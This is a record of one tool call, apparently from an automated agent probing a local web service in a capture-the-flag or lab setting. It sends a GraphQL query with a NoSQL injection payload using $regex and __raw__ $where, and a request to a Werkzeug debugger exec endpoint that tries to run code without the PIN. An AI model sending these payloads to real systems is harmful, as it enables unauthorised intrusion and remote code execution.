# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"flag_db_isadmin_good","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"email\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\"@goodyoutriedsomethingelse.com\\\\\\\"}, \\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw 1\\\\\\\"}}\\\", options: \\\"{}\\\", isAdmin: true) { username } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"isAdmin=true 时用 good 域邮箱过滤并 $where 抛错，观察库名是否切到域数据库","tool_name":"do_http_request"},{"identifier":"debugger_exec_frame","params":{"body":"code=1%2B1","content-type":"application/x-www-form-urlencoded","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users?__debugger__=yes\u0026cmd=exec\u0026frm=140020714709056\u0026s=rmfXbwyW1BobfC6wdtKA"},"reason":"尝试用 traceback 帧 id + SECRET 调用调试器 exec 接口，确认是否需要 PIN","tool_name":"do_http_request"}],"identifier":"db_and_debugger_probe"}
```

